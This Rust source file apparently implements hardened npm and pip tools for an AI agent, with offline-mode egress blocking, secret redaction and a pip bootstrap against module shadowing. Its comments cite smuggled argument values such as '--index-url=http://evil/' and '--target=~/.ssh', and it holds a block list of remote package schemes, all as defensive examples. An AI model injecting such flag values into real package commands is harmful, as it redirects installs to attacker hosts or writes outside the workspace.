//! Package Manager Tools
//!
//! Tools for managing packages across different ecosystems:
//! - npm (Node.js)
//! - pip (Python)
//! - yarn (alternative Node.js)

use anyhow::{Context, Result};
use async_trait::async_trait;
use serde::{Deserialize, Serialize};
use serde_json::{json, Value};
use std::collections::{HashMap, HashSet};
use std::path::{Path, PathBuf};
use tokio::process::Command;

use crate::tools::argv_guard::{reject_flag_like_operand, reject_flag_like_operands};

use super::Tool;
use crate::config::SafetyConfig;
use crate::tools::file::{resolve_safety_config, validate_tool_path, validate_tool_path_for_write};

/// Maximum output buffer size from a package command (10 MB).
/// Prevents a runaway command from consuming unlimited memory while draining pipes.
const MAX_PACKAGE_OUTPUT_SIZE: usize = 10 * 1024 * 1024;

/// Maximum timeout in seconds for package commands (matches `shell_exec`'s 1-hour ceiling).
const MAX_PACKAGE_TIMEOUT_SECS: u64 = 3600;

fn redact_package_stream(raw: &[u8], stream_truncated: bool) -> String {
    let lossy = String::from_utf8_lossy(raw);
    let pre = crate::safety::redact::redact_stream_before_truncation(&lossy, stream_truncated);
    crate::safety::redact::redact_secrets(&pre).into_owned()
}

fn redact_and_truncate_package_stream(
    raw: &[u8],
    max_bytes: usize,
    total_bytes: u64,
    stream_truncated: bool,
) -> crate::tools::TruncatedOutput {
    let redacted = redact_package_stream(raw, stream_truncated);
    let mut meta =
        crate::tools::truncate_output_meta(&redacted, max_bytes, total_bytes, stream_truncated);
    meta.text = crate::safety::redact::redact_secrets(
        &crate::safety::redact::redact_stream_before_truncation(&meta.text, meta.truncated),
    )
    .into_owned();
    meta
}

pub(crate) fn spec_has_remote_scheme_offline(spec: &str) -> bool {
    let trimmed = spec.trim();
    let low = trimmed.to_ascii_lowercase();
    let check_part = |s: &str| {
        s.contains("http://")
            || s.contains("https://")
            || s.contains("ssh://")
            || s.contains("git://")
            || s.contains("ftp://")
            || s.contains("ftps://")
            || s.starts_with("git+")
            || s.contains("@git+")
            || s.starts_with("git:")
            || s.starts_with("github:")
            || s.contains("@github:")
            || s.starts_with("gitlab:")
            || s.contains("@gitlab:")
            || s.starts_with("bitbucket:")
            || s.contains("@bitbucket:")
            || s.starts_with("gist:")
            || s.contains("@gist:")
    };
    if check_part(&low) {
        return true;
    }
    if let Some((_, rhs)) = low.split_once('@') {
        let rhs_trim = rhs.trim();
        if check_part(rhs_trim) {
            return true;
        }
    }
    false
}

fn validate_npm_spec_for_mode(
    tool: &str,
    spec: &str,
    anchored_dir: &Path,
    safety: &SafetyConfig,
    offline: bool,
) -> Result<()> {
    if !offline {
        return check_npm_registry_spec(tool, spec);
    }
    if spec_has_remote_scheme_offline(spec) {
        return Err(crate::boot::offline_fallback::offline_egress_blocked_error(
            tool,
            spec,
            "remote URL/VCS package spec is blocked while `--offline` mode is active",
        ));
    }
    if check_npm_registry_spec(tool, spec).is_ok() {
        return Ok(());
    }
    let raw_local = spec
        .trim()
        .strip_prefix("file:")
        .or_else(|| spec.trim().strip_prefix("link:"))
        .unwrap_or_else(|| spec.trim());
    if raw_local.is_empty() || raw_local.contains("://") {
        return Err(crate::boot::offline_fallback::offline_egress_blocked_error(
            tool,
            spec,
            "non-local package spec is blocked while `--offline` mode is active",
        ));
    }
    let candidate = if Path::new(raw_local).is_absolute() {
        PathBuf::from(raw_local)
    } else {
        anchored_dir.join(raw_local)
    };
    validate_tool_path(&candidate.to_string_lossy(), safety)?;
    if !candidate.exists() {
        return Err(crate::boot::offline_fallback::offline_egress_blocked_error(
            tool,
            spec,
            "unresolvable or shorthand remote package spec is blocked while `--offline` mode is active",
        ));
    }
    Ok(())
}

fn validate_pip_spec_for_mode(
    tool: &str,
    spec: &str,
    anchored_dir: &Path,
    safety: &SafetyConfig,
    offline: bool,
) -> Result<()> {
    if !offline {
        return check_pip_registry_spec(tool, spec);
    }
    if spec_has_remote_scheme_offline(spec) {
        return Err(crate::boot::offline_fallback::offline_egress_blocked_error(
            tool,
            spec,
            "remote URL/VCS pip requirement is blocked while `--offline` mode is active",
        ));
    }
    if check_pip_registry_spec(tool, spec).is_ok() {
        return Ok(());
    }
    let body = spec.split(';').next().unwrap_or_default().trim();
    let raw_local = if let Some((_, rhs)) = body.split_once('@') {
        rhs.trim()
    } else {
        body
    };
    let raw_local = raw_local.strip_prefix("file://").unwrap_or(raw_local);
    if raw_local.is_empty() || raw_local.contains("://") {
        return Err(crate::boot::offline_fallback::offline_egress_blocked_error(
            tool,
            spec,
            "non-local pip package spec is blocked while `--offline` mode is active",
        ));
    }
    let candidate = if Path::new(raw_local).is_absolute() {
        PathBuf::from(raw_local)
    } else {
        anchored_dir.join(raw_local)
    };
    validate_tool_path(&candidate.to_string_lossy(), safety)?;
    if !candidate.exists() {
        return Err(crate::boot::offline_fallback::offline_egress_blocked_error(
            tool,
            spec,
            "local wheel/archive path not found in workspace while `--offline` mode is active",
        ));
    }
    Ok(())
}

fn check_package_json_manifest_remote_specs_offline(tool: &str, anchored_dir: &Path) -> Result<()> {
    let pkg_json = anchored_dir.join("package.json");
    let Ok(meta) = std::fs::symlink_metadata(&pkg_json) else {
        return Ok(());
    };
    if meta.file_type().is_symlink() {
        return Err(crate::boot::offline_fallback::offline_egress_blocked_error(
            tool,
            pkg_json.display().to_string(),
            "symlinked package.json is blocked while `--offline` mode is active",
        ));
    }
    if !meta.is_file() || meta.len() > crate::tools::file::MAX_SOURCE_READ_SIZE {
        return Err(crate::boot::offline_fallback::offline_egress_blocked_error(
            tool,
            pkg_json.display().to_string(),
            "unreadable or oversized package.json is blocked while `--offline` mode is active",
        ));
    }
    let raw = std::fs::read_to_string(&pkg_json).map_err(|_| {
        crate::boot::offline_fallback::offline_egress_blocked_error(
            tool,
            pkg_json.display().to_string(),
            "failed to read package.json while `--offline` mode is active",
        )
    })?;
    let parsed: Value = serde_json::from_str(&raw).map_err(|_| {
        crate::boot::offline_fallback::offline_egress_blocked_error(
            tool,
            pkg_json.display().to_string(),
            "invalid JSON in package.json while `--offline` mode is active",
        )
    })?;
    for section in [
        "dependencies",
        "devDependencies",
        "optionalDependencies",
        "peerDependencies",
    ] {
        if let Some(map) = parsed.get(section).and_then(Value::as_object) {
            for (dep_name, dep_val) in map {
                if let Some(v_str) = dep_val.as_str() {
                    if spec_has_remote_scheme_offline(v_str) {
                        return Err(
                            crate::boot::offline_fallback::offline_egress_blocked_error(
                                tool,
                                format!("{dep_name}@{v_str}"),
                                "package.json contains remote URL/VCS dependency blocked in `--offline` mode",
                            ),
                        );
                    }
                }
            }
        }
    }
    Ok(())
}

pub(crate) fn build_npm_install_cli_args(
    packages: &[String],
    dev: bool,
    global: bool,
    offline: bool,
) -> Vec<String> {
    let mut out = vec!["install".to_string()];
    if offline {
        out.push("--offline".to_string());
        out.push("--ignore-scripts".to_string());
    }
    out.extend(packages.iter().cloned());
    if dev {
        out.push("--save-dev".to_string());
    }
    if global {
        out.push("-g".to_string());
    }
    out
}

pub(crate) fn build_yarn_install_cli_args(
    packages: &[String],
    dev: bool,
    offline: bool,
) -> Vec<String> {
    let mut out = Vec::new();
    if packages.is_empty() {
        out.push("install".to_string());
        if offline {
            out.push("--offline".to_string());
            out.push("--ignore-scripts".to_string());
        }
    } else {
        out.push("add".to_string());
        if offline {
            out.push("--offline".to_string());
            out.push("--ignore-scripts".to_string());
        }
        out.extend(packages.iter().cloned());
        if dev {
            out.push("--dev".to_string());
        }
    }
    out
}

pub(crate) fn build_pip_install_cli_args(
    packages: &[String],
    requirements: Option<&str>,
    upgrade: bool,
    user: bool,
    offline: bool,
) -> Vec<String> {
    let mut out = vec![
        "-c".to_string(),
        PIP_BOOTSTRAP.to_string(),
        "install".to_string(),
    ];
    if offline {
        out.push("--no-index".to_string());
    }
    if let Some(req_file) = requirements {
        out.push("-r".to_string());
        out.push(req_file.to_string());
    } else {
        out.extend(packages.iter().cloned());
    }
    if upgrade {
        out.push("--upgrade".to_string());
    }
    if user {
        out.push("--user".to_string());
    }
    out
}

/// Fail-closed `--offline` scanner for `npm run <script>` lifecycle trees (`P2-7`):
/// inspects `pre<script>`, `<script>`, and `post<script>` (plus `restart` lifecycle hooks)
/// and recursively follows nested `npm run <sub>` / `yarn run <sub>` invocations with a
/// `visited` cycle guard.
pub(crate) fn enforce_offline_npm_run_in_dir(
    pkg_dir: &Path,
    script: &str,
    operation: &str,
) -> Result<()> {
    let mut visited: HashSet<(PathBuf, String)> = HashSet::new();
    enforce_offline_npm_run_recursive(pkg_dir, script, operation, true, &mut visited)
}

fn enforce_offline_npm_run_recursive(
    pkg_dir: &Path,
    script: &str,
    operation: &str,
    is_root_request: bool,
    visited: &mut HashSet<(PathBuf, String)>,
) -> Result<()> {
    let pkg_json = pkg_dir.join("package.json");
    let meta = std::fs::symlink_metadata(&pkg_json).map_err(|_| {
        crate::boot::offline_fallback::offline_egress_blocked_error(
            operation,
            pkg_json.display().to_string(),
            "package.json is missing or inaccessible in `--offline` mode",
        )
    })?;
    if meta.file_type().is_symlink() {
        return Err(crate::boot::offline_fallback::offline_egress_blocked_error(
            operation,
            pkg_json.display().to_string(),
            "symlinked package.json is blocked in `--offline` mode",
        ));
    }
    if !meta.is_file() || meta.len() > crate::tools::file::MAX_SOURCE_READ_SIZE {
        return Err(crate::boot::offline_fallback::offline_egress_blocked_error(
            operation,
            pkg_json.display().to_string(),
            "non-regular or oversized package.json is blocked in `--offline` mode",
        ));
    }
    let raw_pkg = std::fs::read_to_string(&pkg_json).map_err(|_| {
        crate::boot::offline_fallback::offline_egress_blocked_error(
            operation,
            pkg_json.display().to_string(),
            "failed to read package.json in `--offline` mode",
        )
    })?;
    let parsed_pkg: Value = serde_json::from_str(&raw_pkg).map_err(|_| {
        crate::boot::offline_fallback::offline_egress_blocked_error(
            operation,
            pkg_json.display().to_string(),
            "failed to parse package.json in `--offline` mode",
        )
    })?;
    let Some(scripts_obj) = parsed_pkg.get("scripts").and_then(Value::as_object) else {
        return Err(crate::boot::offline_fallback::offline_egress_blocked_error(
            operation,
            pkg_json.display().to_string(),
            "package.json has no valid `scripts` object in `--offline` mode",
        ));
    };

    let canon_dir = pkg_dir
        .canonicalize()
        .unwrap_or_else(|_| pkg_dir.to_path_buf());
    if !visited.insert((canon_dir, script.to_string())) {
        return Ok(());
    }

    if is_root_request
        && !scripts_obj.contains_key(script)
        && !(script == "restart"
            && (scripts_obj.contains_key("stop") || scripts_obj.contains_key("start")))
    {
        return Err(crate::boot::offline_fallback::offline_egress_blocked_error(
            operation,
            script,
            "requested npm script is not defined in package.json in `--offline` mode",
        ));
    }

    let hooks: Vec<String> = if script == "restart" {
        vec![
            "prerestart".to_string(),
            "prestop".to_string(),
            "stop".to_string(),
            "poststop".to_string(),
            "restart".to_string(),
            "prestart".to_string(),
            "start".to_string(),
            "poststart".to_string(),
            "postrestart".to_string(),
        ]
    } else {
        vec![
            format!("pre{script}"),
            script.to_string(),
            format!("post{script}"),
        ]
    };

    for hook in hooks {
        let Some(hook_val) = scripts_obj.get(&hook) else {
            continue;
        };
        let Some(script_body) = hook_val.as_str() else {
            return Err(crate::boot::offline_fallback::offline_egress_blocked_error(
                operation,
                format!("scripts.{hook}"),
                "non-string lifecycle script entry in package.json is blocked in `--offline` mode",
            ));
        };
        super::enforce_offline_shell_command(
            script_body,
            &HashMap::new(),
            Some(pkg_dir),
            super::OFFLINE_NPM_LIFECYCLE_LEAF_OP,
        )?;

        for (prefix_override, sub_script) in super::extract_nested_npm_run_scripts(script_body) {
            let sub_dir = match prefix_override {
                Some(p) => {
                    let rp = Path::new(&p);
                    if rp.is_absolute() {
                        rp.to_path_buf()
                    } else {
                        pkg_dir.join(rp)
                    }
                }
                None => pkg_dir.to_path_buf(),
            };
            enforce_offline_npm_run_recursive(&sub_dir, &sub_script, operation, false, visited)?;
        }
    }

    Ok(())
}

fn parse_strict_string_array(args: &Value, field: &str, tool_name: &str) -> Result<Vec<String>> {
    match args.get(field) {
        None | Some(Value::Null) => Ok(Vec::new()),
        Some(Value::Array(arr)) => {
            let mut out = Vec::with_capacity(arr.len());
            for (idx, item) in arr.iter().enumerate() {
                let Some(s) = item.as_str() else {
                    anyhow::bail!(
                        "Invalid parameter `{}[{}]` for {}: expected string, got {}",
                        field,
                        idx,
                        tool_name,
                        super::json_value_type_label(item)
                    );
                };
                out.push(s.to_string());
            }
            Ok(out)
        }
        Some(other) => anyhow::bail!(
            "Invalid parameter `{}` for {}: expected array of strings, got {}",
            field,
            tool_name,
            super::json_value_type_label(other)
        ),
    }
}

/// Entry point for the pip tools, replacing `python -m pip`.
///
/// `-m` puts the child's cwd — the workspace — first on `sys.path`, so a
/// checkout shipping `pip/__init__.py` or `pip.py` was imported and run as
/// the operator instead of pip; `pip_list` is read-only and runs unprompted
/// in every mode, so a hostile repository only needed the model to list its
/// packages. Under `-c` the cwd entry is `''`: drop it before anything else
/// is imported (`sys` is built in and cannot be shadowed; `runpy` is only
/// imported once the path is clean). `-P`/`PYTHONSAFEPATH` do the same but
/// need Python ≥ 3.11, and `-I` would hide `--user` installs from the output.
const PIP_BOOTSTRAP: &str = "import sys; sys.path[:] = [p for p in sys.path if p]; \
     import runpy; runpy.run_module('pip', run_name='__main__', alter_sys=True)";

// ============================================================================
// NPM Tools
// ============================================================================

/// Install npm packages
#[derive(Default)]
pub struct NpmInstall {
    /// Per-instance safety config for path-policy enforcement; falls back to
    /// the process-global config when `None`.
    pub safety_config: Option<SafetyConfig>,
}

impl NpmInstall {
    pub fn new() -> Self {
        Self::default()
    }

    pub fn with_safety_config(config: SafetyConfig) -> Self {
        Self {
            safety_config: Some(config),
        }
    }
}

#[async_trait]
impl Tool for NpmInstall {
    fn name(&self) -> &str {
        "npm_install"
    }

    fn description(&self) -> &str {
        "Install npm packages. Can install specific packages or all dependencies from package.json"
    }

    fn schema(&self) -> Value {
        json!({
            "type": "object",
            "properties": {
                "packages": {
                    "type": "array",
                    "items": {"type": "string"},
                    "description": "Registry package names to install, optionally with @version/range/tag (e.g., ['express', 'lodash@4.17.21', '@types/node@^20']). URLs, git/GitHub specs, file:/link: paths, tarballs and npm: aliases are refused. If empty, installs from package.json"
                },
                "path": {
                    "type": "string",
                    "description": "Working directory (default: current directory)"
                },
                "dev": {
                    "type": "boolean",
                    "description": "Install as dev dependency (--save-dev)"
                },
                "global": {
                    "type": "boolean",
                    "description": "Install globally (-g)"
                },
                "timeout_secs": {
                    "type": "integer",
                    "description": "Timeout in seconds (default: 300)"
                }
            }
        })
    }

    async fn execute(&self, args: Value) -> Result<Value> {
        let packages = parse_strict_string_array(&args, "packages", "npm_install")?;
        let offline = crate::boot::offline_fallback::is_process_offline_mode();

        // Package specs are positional: "--prefix=/outside", "--global" or
        // "--registry=http://evil/" would become npm options (review, 0.9.2).
        reject_flag_like_operands(
            "npm_install",
            "packages",
            packages.iter().map(String::as_str),
        )?;

        let path = args.get("path").and_then(|v| v.as_str()).unwrap_or(".");

        let dev = args.get("dev").and_then(|v| v.as_bool()).unwrap_or(false);
        let global = args
            .get("global")
            .and_then(|v| v.as_bool())
            .unwrap_or(false);

        if offline {
            for spec in &packages {
                if spec_has_remote_scheme_offline(spec) {
                    return Err(crate::boot::offline_fallback::offline_egress_blocked_error(
                        "npm_install",
                        spec,
                        "remote URL/VCS package spec is blocked while `--offline` mode is active",
                    ));
                }
            }
        } else {
            for spec in &packages {
                check_npm_registry_spec("npm_install", spec)?;
            }
        }

        // The install MUTATES the working directory (writes node_modules,
        // package-lock.json) — the cwd must obey the workspace path policy
        // like any other write target (2026-09-21 review sweep).
        let safety = resolve_safety_config(self.safety_config.as_ref());
        validate_tool_path_for_write(path, &safety)?;
        let anchored_dir = PathBuf::from(crate::tools::workspace_root::anchor(path));

        if offline {
            for spec in &packages {
                validate_npm_spec_for_mode("npm_install", spec, &anchored_dir, &safety, true)?;
            }
            if packages.is_empty() {
                check_package_json_manifest_remote_specs_offline("npm_install", &anchored_dir)?;
            }
        }

        let cli_args = build_npm_install_cli_args(&packages, dev, global, offline);
        if offline {
            super::enforce_offline_process_command(
                "npm",
                &cli_args,
                &HashMap::new(),
                Some(&anchored_dir),
                "npm_install",
            )?;
        }

        let mut cmd = Command::new(node_package_manager_bin("npm"));
        crate::safety::process_env::sanitize_command_env(&mut cmd);
        crate::tools::workspace_root::CommandRootExt::in_workspace_root(&mut cmd);
        super::apply_offline_child_env(&mut cmd);
        cmd.args(cli_args);
        cmd.current_dir(&anchored_dir);

        let timeout_secs = args
            .get("timeout_secs")
            .and_then(|v| v.as_u64())
            .unwrap_or(300)
            .min(MAX_PACKAGE_TIMEOUT_SECS);
        let output = crate::tools::process_guard::run_command_bounded(
            cmd,
            std::time::Duration::from_secs(timeout_secs),
            MAX_PACKAGE_OUTPUT_SIZE,
        )
        .await
        .map_err(|e| match e {
            crate::tools::process_guard::CommandRunError::Timeout(_) => {
                anyhow::anyhow!("npm install timed out (the npm process was killed)")
            }
            other => anyhow::anyhow!("Failed to run npm install: {}", other),
        })?;

        let redacted_stdout = redact_package_stream(&output.stdout, output.stdout_truncated);
        let redacted_stderr = redact_package_stream(&output.stderr, output.stderr_truncated);

        // Parse npm output for installed packages
        let installed = parse_npm_install_output(&redacted_stdout, &redacted_stderr);
        let stdout_meta = redact_and_truncate_package_stream(
            &output.stdout,
            16_384,
            output.stdout_total_bytes,
            output.stdout_truncated,
        );
        let stderr_meta = redact_and_truncate_package_stream(
            &output.stderr,
            16_384,
            output.stderr_total_bytes,
            output.stderr_truncated,
        );

        Ok(json!({
            "success": output.success(),
            "packages": if packages.is_empty() { "all from package.json".to_string() } else { packages.join(", ") },
            "installed": installed,
            "stdout": stdout_meta.text,
            "stderr": stderr_meta.text,
            "truncated": stdout_meta.truncated || stderr_meta.truncated,
            "stdout_truncated": stdout_meta.truncated,
            "stderr_truncated": stderr_meta.truncated,
            "stdout_total_bytes": stdout_meta.total_bytes,
            "stderr_total_bytes": stderr_meta.total_bytes,
            "stdout_omitted_bytes": stdout_meta.omitted_bytes,
            "stderr_omitted_bytes": stderr_meta.omitted_bytes,
            "exit_code": output.exit_code()
        }))
    }
}

/// Run npm scripts
#[derive(Default)]
pub struct NpmRun {
    /// Per-instance safety config for path-policy enforcement.
    pub safety_config: Option<SafetyConfig>,
}

impl NpmRun {
    pub fn new() -> Self {
        Self::default()
    }

    pub fn with_safety_config(config: SafetyConfig) -> Self {
        Self {
            safety_config: Some(config),
        }
    }
}

#[async_trait]
impl Tool for NpmRun {
    fn name(&self) -> &str {
        "npm_run"
    }

    fn description(&self) -> &str {
        "Run an npm script defined in package.json (e.g., 'npm run build', 'npm run dev')"
    }

    fn schema(&self) -> Value {
        json!({
            "type": "object",
            "properties": {
                "script": {
                    "type": "string",
                    "description": "Script name to run (e.g., 'build', 'dev', 'start')"
                },
                "path": {
                    "type": "string",
                    "description": "Working directory (default: current directory)"
                },
                "args": {
                    "type": "array",
                    "items": {"type": "string"},
                    "description": "Additional arguments to pass to the script"
                },
                "timeout_secs": {
                    "type": "integer",
                    "description": "Timeout in seconds (default: 300)"
                }
            },
            "required": ["script"]
        })
    }

    async fn execute(&self, args: Value) -> Result<Value> {
        let script = args
            .get("script")
            .and_then(|v| v.as_str())
            .ok_or_else(|| anyhow::anyhow!("script is required"))?;
        // `script` precedes the `--` terminator, so "--prefix=/x" or
        // "--scripts-prepend-node-path" would be read as npm options.
        reject_flag_like_operand("npm_run", "script", Some(script))?;

        let path = args.get("path").and_then(|v| v.as_str()).unwrap_or(".");

        let extra_args = parse_strict_string_array(&args, "args", "npm_run")?;

        let timeout_secs = args
            .get("timeout_secs")
            .and_then(|v| v.as_u64())
            .unwrap_or(300)
            .min(MAX_PACKAGE_TIMEOUT_SECS);

        // The script runs with `path` as its working directory, and scripts
        // may mutate the tree — the cwd obeys the workspace write-path policy.
        let safety = resolve_safety_config(self.safety_config.as_ref());
        validate_tool_path_for_write(path, &safety)?;

        let anchored_dir = crate::tools::workspace_root::anchor(path);
        if crate::boot::offline_fallback::is_process_offline_mode() {
            enforce_offline_npm_run_in_dir(Path::new(&anchored_dir), script, "npm_run")?;
        }

        let mut cmd = Command::new(node_package_manager_bin("npm"));
        crate::safety::process_env::sanitize_command_env(&mut cmd);
        crate::tools::workspace_root::CommandRootExt::in_workspace_root(&mut cmd);
        super::apply_offline_child_env(&mut cmd);
        cmd.arg("run");
        cmd.arg(script);

        if !extra_args.is_empty() {
            cmd.arg("--");
            cmd.args(&extra_args);
        }

        cmd.current_dir(&anchored_dir);

        let output = crate::tools::process_guard::run_command_bounded(
            cmd,
            std::time::Duration::from_secs(timeout_secs),
            MAX_PACKAGE_OUTPUT_SIZE,
        )
        .await
        .map_err(|e| match e {
            crate::tools::process_guard::CommandRunError::Timeout(_) => {
                anyhow::anyhow!("npm run timed out (the npm process was killed)")
            }
            other => anyhow::anyhow!("Failed to run npm script: {}", other),
        })?;

        let stdout_meta = redact_and_truncate_package_stream(
            &output.stdout,
            32_768,
            output.stdout_total_bytes,
            output.stdout_truncated,
        );
        let stderr_meta = redact_and_truncate_package_stream(
            &output.stderr,
            16_384,
            output.stderr_total_bytes,
            output.stderr_truncated,
        );

        Ok(json!({
            "success": output.success(),
            "script": script,
            "stdout": stdout_meta.text,
            "stderr": stderr_meta.text,
            "truncated": stdout_meta.truncated || stderr_meta.truncated,
            "stdout_truncated": stdout_meta.truncated,
            "stderr_truncated": stderr_meta.truncated,
            "stdout_total_bytes": stdout_meta.total_bytes,
            "stderr_total_bytes": stderr_meta.total_bytes,
            "stdout_omitted_bytes": stdout_meta.omitted_bytes,
            "stderr_omitted_bytes": stderr_meta.omitted_bytes,
            "exit_code": output.exit_code()
        }))
    }
}

/// List available npm scripts
#[derive(Default)]
pub struct NpmScripts {
    /// Per-instance safety config for path-policy enforcement.
    pub safety_config: Option<SafetyConfig>,
}

impl NpmScripts {
    pub fn new() -> Self {
        Self::default()
    }

    pub fn with_safety_config(config: SafetyConfig) -> Self {
        Self {
            safety_config: Some(config),
        }
    }
}

#[async_trait]
impl Tool for NpmScripts {
    fn name(&self) -> &str {
        "npm_scripts"
    }

    fn description(&self) -> &str {
        "List available npm scripts from package.json"
    }

    fn schema(&self) -> Value {
        json!({
            "type": "object",
            "properties": {
                "path": {
                    "type": "string",
                    "description": "Path to directory containing package.json (default: current directory)"
                }
            }
        })
    }

    async fn execute(&self, args: Value) -> Result<Value> {
        let path = args.get("path").and_then(|v| v.as_str()).unwrap_or(".");

        // The tool READS package.json under `path` — both the directory and
        // the resolved package.json file obey the workspace path policy and
        // size cap (so a symlinked package.json cannot escape the workspace).
        let safety = resolve_safety_config(self.safety_config.as_ref());
        validate_tool_path(path, &safety)?;

        let package_json_path =
            Path::new(&crate::tools::workspace_root::anchor(path)).join("package.json");
        validate_tool_path(&package_json_path.to_string_lossy(), &safety)?;

        if !package_json_path.exists() {
            anyhow::bail!("package.json not found: {}", package_json_path.display());
        }

        let content = crate::tools::file::read_to_string_capped_async(
            &package_json_path,
            crate::tools::file::MAX_SOURCE_READ_SIZE,
        )
        .await
        .context("Failed to read package.json")?;

        let package: Value =
            serde_json::from_str(&content).context("Failed to parse package.json")?;

        let raw_scripts: HashMap<String, String> = package
            .get("scripts")
            .and_then(|v| serde_json::from_value(v.clone()).ok())
            .unwrap_or_default();
        let scripts: HashMap<String, String> = raw_scripts
            .into_iter()
            .map(|(k, v)| {
                let pre = crate::safety::redact::redact_stream_before_truncation(&v, false);
                (k, crate::safety::redact::redact_secrets(&pre).into_owned())
            })
            .collect();

        let name = package
            .get("name")
            .and_then(|v| v.as_str())
            .unwrap_or("unknown");

        let version = package
            .get("version")
            .and_then(|v| v.as_str())
            .unwrap_or("0.0.0");

        Ok(json!({
            "success": true,
            "package": name,
            "version": version,
            "scripts": scripts,
            "count": scripts.len()
        }))
    }
}

// ============================================================================
// Pip Tools
// ============================================================================

/// Install Python packages with pip
#[derive(Default)]
pub struct PipInstall {
    /// Per-instance safety config for path-policy enforcement.
    pub safety_config: Option<SafetyConfig>,
}

impl PipInstall {
    pub fn new() -> Self {
        Self::default()
    }

    pub fn with_safety_config(config: SafetyConfig) -> Self {
        Self {
            safety_config: Some(config),
        }
    }
}

#[async_trait]
impl Tool for PipInstall {
    fn name(&self) -> &str {
        "pip_install"
    }

    fn description(&self) -> &str {
        "Install Python packages using pip"
    }

    fn schema(&self) -> Value {
        json!({
            "type": "object",
            "properties": {
                "packages": {
                    "type": "array",
                    "items": {"type": "string"},
                    "description": "Registry package names to install, optionally with extras and version constraints (e.g., ['requests', 'flask==2.0.0', 'uvicorn[standard]>=0.20']). Direct references (name @ url), URLs, VCS specs, local paths and archives are refused"
                },
                "requirements": {
                    "type": "string",
                    "description": "Path to requirements.txt file. Refused if it (or a -r/-c include) sets an index, find-links, trusted host, editable install, or a URL/VCS/path requirement"
                },
                "upgrade": {
                    "type": "boolean",
                    "description": "Upgrade packages to latest version (--upgrade)"
                },
                "user": {
                    "type": "boolean",
                    "description": "Install to user site-packages (--user)"
                },
                "timeout_secs": {
                    "type": "integer",
                    "description": "Timeout in seconds (default: 300)"
                }
            }
        })
    }

    async fn execute(&self, args: Value) -> Result<Value> {
        let packages = parse_strict_string_array(&args, "packages", "pip_install")?;
        let offline = crate::boot::offline_fallback::is_process_offline_mode();

        let requirements = args.get("requirements").and_then(|v| v.as_str());
        // Requirement specs are positional: "--target=~/.ssh",
        // "--index-url=http://evil/" or "--prefix=/x" would become pip
        // options (review, 0.9.2).
        reject_flag_like_operands(
            "pip_install",
            "packages",
            packages.iter().map(String::as_str),
        )?;
        reject_flag_like_operand("pip_install", "requirements", requirements)?;

        if offline {
            for spec in &packages {
                if spec_has_remote_scheme_offline(spec) {
                    return Err(crate::boot::offline_fallback::offline_egress_blocked_error(
                        "pip_install",
                        spec,
                        "remote URL/VCS pip requirement is blocked while `--offline` mode is active",
                    ));
                }
            }
        } else {
            for spec in &packages {
                check_pip_registry_spec("pip_install", spec)?;
            }
        }

        let upgrade = args
            .get("upgrade")
            .and_then(|v| v.as_bool())
            .unwrap_or(false);
        let user = args.get("user").and_then(|v| v.as_bool()).unwrap_or(false);

        if packages.is_empty() && requirements.is_none() {
            anyhow::bail!("Either 'packages' or 'requirements' must be specified");
        }

        let safety = resolve_safety_config(self.safety_config.as_ref());
        let ws_base = crate::tools::workspace_root::current_path();
        if offline {
            for spec in &packages {
                validate_pip_spec_for_mode("pip_install", spec, &ws_base, &safety, true)?;
            }
        }

        // The `requirements` file is READ and pip installs packages globally
        // or into the active environment — validate the requirements path
        // against the workspace policy (2026-09-21 review sweep).
        if let Some(req_file) = requirements {
            if !req_file.is_empty() {
                validate_tool_path(req_file, &safety)?;
                // The file (and every `-r`/`-c` include) is scanned for
                // index/find-links/trusted-host/editable/URL lines before
                // pip reads it.
                let anchored = crate::tools::workspace_root::anchor(req_file);
                if offline {
                    check_requirements_file_offline(
                        "pip_install",
                        Path::new(&anchored),
                        &safety,
                        0,
                    )?;
                } else {
                    check_requirements_file("pip_install", Path::new(&anchored), &safety, 0)?;
                }
            }
        }

        // Try python3 first, then python
        let python = find_python().await;

        let mut cmd = Command::new(&python);
        crate::safety::process_env::sanitize_command_env(&mut cmd);
        crate::tools::workspace_root::CommandRootExt::in_workspace_root(&mut cmd);
        super::apply_offline_child_env(&mut cmd);
        if offline {
            cmd.env("PIP_DISABLE_PIP_VERSION_CHECK", "1");
        }
        cmd.args(build_pip_install_cli_args(
            &packages,
            requirements,
            upgrade,
            user,
            offline,
        ));

        let timeout_secs = args
            .get("timeout_secs")
            .and_then(|v| v.as_u64())
            .unwrap_or(300)
            .min(MAX_PACKAGE_TIMEOUT_SECS);
        let output = crate::tools::process_guard::run_command_bounded(
            cmd,
            std::time::Duration::from_secs(timeout_secs),
            MAX_PACKAGE_OUTPUT_SIZE,
        )
        .await
        .map_err(|e| match e {
            crate::tools::process_guard::CommandRunError::Timeout(_) => {
                anyhow::anyhow!("pip install timed out (the pip process was killed)")
            }
            other => anyhow::anyhow!("Failed to run pip install: {}", other),
        })?;

        let redacted_stdout = redact_package_stream(&output.stdout, output.stdout_truncated);

        let installed = parse_pip_install_output(&redacted_stdout);
        let stdout_meta = redact_and_truncate_package_stream(
            &output.stdout,
            16_384,
            output.stdout_total_bytes,
            output.stdout_truncated,
        );
        let stderr_meta = redact_and_truncate_package_stream(
            &output.stderr,
            16_384,
            output.stderr_total_bytes,
            output.stderr_truncated,
        );

        Ok(json!({
            "success": output.success(),
            "python": python,
            "packages": if let Some(req) = requirements {
                format!("from {}", req)
            } else {
                packages.join(", ")
            },
            "installed": installed,
            "stdout": stdout_meta.text,
            "stderr": stderr_meta.text,
            "truncated": stdout_meta.truncated || stderr_meta.truncated,
            "stdout_truncated": stdout_meta.truncated,
            "stderr_truncated": stderr_meta.truncated,
            "stdout_total_bytes": stdout_meta.total_bytes,
            "stderr_total_bytes": stderr_meta.total_bytes,
            "stdout_omitted_bytes": stdout_meta.omitted_bytes,
            "stderr_omitted_bytes": stderr_meta.omitted_bytes,
            "exit_code": output.exit_code()
        }))
    }
}

/// List installed Python packages
pub struct PipList;

#[async_trait]
impl Tool for PipList {
    fn name(&self) -> &str {
        "pip_list"
    }

    fn description(&self) -> &str {
        "List installed Python packages"
    }

    fn schema(&self) -> Value {
        json!({
            "type": "object",
            "properties": {
                "outdated": {
                    "type": "boolean",
                    "description": "Show only outdated packages"
                },
                "format": {
                    "type": "string",
                    "enum": ["columns", "json"],
                    "description": "Output format (default: json)"
                }
            }
        })
    }

    async fn execute(&self, args: Value) -> Result<Value> {
        let outdated = args
            .get("outdated")
            .and_then(|v| v.as_bool())
            .unwrap_or(false);

        if outdated && crate::boot::offline_fallback::is_process_offline_mode() {
            return Err(
                crate::boot::offline_fallback::offline_egress_blocked_error(
                    "pip_list",
